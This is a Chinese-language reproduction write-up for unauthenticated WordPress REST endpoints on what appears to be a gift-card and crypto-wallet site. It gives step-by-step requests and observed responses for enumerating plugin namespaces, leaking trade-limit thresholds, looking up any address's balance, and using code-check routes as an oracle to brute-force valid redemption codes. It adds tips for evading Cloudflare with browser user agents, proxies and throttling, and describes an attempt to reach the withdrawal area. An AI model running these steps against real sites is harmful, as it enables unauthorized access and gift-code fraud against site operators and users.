## 原理

WordPress 的 REST 路由由插件自注册（register_rest_route）。当自研命名空间里的回调把 permission_callback 写成
`__return_true`（或忘记写），该命名空间即整段匿名可达。常见于钱包/兑换码类业务插件，路由名往往直接暴露业务语义
（wallet、giftocash、unique-redemption），可据此枚举。

本例站点的自研命名空间清单（GET /wp-json/ 返回）：
wallet/v1、bp2p/v1、giftocash/v1、unique-redemption/v1、wpok/wpum/v1、crypto/v1、etb/v1

## 前置条件

- 目标为 WordPress（/wp-json/ 可访问，返回 namespaces JSON）
- 仅需 HTTPS 可达；无需账号、Cookie、Token
- 云防护前置时带浏览器 UA、经代理、限速 1~2 QPS

## 复现步骤

### 1. 枚举命名空间

```
GET /wp-json/ HTTP/2
Host: TARGET
User-Agent: <浏览器 UA>
```

判据：200，body.namespaces 出现非 wp/v2 的自研命名空间。

### 2. 读取交易额度与风控阈值（匿名）

```
GET /wp-json/wallet/v1/trade-limits HTTP/2
Host: TARGET
User-Agent: <浏览器 UA>
```

实测回显：

```
{"allowed":true,"trades_last_hour":0,"trades_last_24_hours":0,
 "remaining_hour":3,"remaining_24_hours":5,"message":""}
```

判据：200 且含 remaining_hour / remaining_24_hours → 服务端限流阈值（每小时 3 笔、每 24 小时 5 笔）直接外泄。

### 3. 任意地址余额查询（匿名）

```
GET /wp-json/wallet/v1/balance?address=0x0000000000000000000000000000000000000001 HTTP/2
Host: TARGET
User-Agent: <浏览器 UA>
```

实测回显：

```
{"balance":"0.00000000","usd_value":"0.00","network":"btc",
 "last_updated":"2026-11-08 14:05:18"}
```

缺 address 时返回 400 `{"code":"rest_missing_callback_param",...}` —— 可反向确认参数名（对未知端点同样先打空参拿 400 取参数名）。

判据：200 且有 balance 字段；换个地址仍返回同结构（说明不是当前会话余额，而是按参数直查）。

### 4. 兑换码存在性 oracle（匿名枚举）

```
GET /wp-json/unique-redemption/v1/check?code=TEST123
→ 200 {"ok":true,"exists":false}

GET /wp-json/giftocash/v1/validate-apple-code?code=XXXXXXXXXXXXXXXX
→ 200 {"valid":true,"exists":false,"error":"","code":"XXXXXXXXXXXXXXXX"}
```

判据：200 且回 exists/valid；对随机码恒 exists:false，可当存在性预言机灌字典批量筛有效码。

### 5. 负控：确认差异，排除「整站匿名开放」

```
GET /wp-json/wallet/v1/address
→ 401 {"code":"rest_forbidden","message":"Sorry, you are not allowed to do that."}
```

同命名空间下写面/地址面 401、读面 200 —— 差异成立才可定性为权限控制缺口，而非站点整体无鉴权。
同类 401 端点还有 wallet/v1/save-address、etb/v1/overview。

## 失败/踩坑

- **返回的是 SPA/HTML 首页**：多半 nginx 把 /wp-json/* 重写了一部分，先 GET /wp-json/ 确认命名空间确实存在再打具体路由。
- **全部 401/403**：permission_callback 已补，或 Cloudflare 挑战（换浏览器 UA、降速、经出口代理）。
- **rest_no_route**：命名空间存在但路由名猜错，从该站点前端 bundle 里 grep `wp-json/<ns>/` 取真实路由。
- **自助注册走不通**：本例 POST /register/（action=register_user + 页面 gifto_register_nonce）返回 200 整页但无提示，
 随后 POST /wp-login.php 回 "ERROR: Incorrect Username or Password"、jar 无 wordpress_logged_in —— 账号未落库，
 因此进不去卖卡→余额→提现的认证区，链路止步于此。后续若拿到账号，优先复核 save-address 与 etb 面。
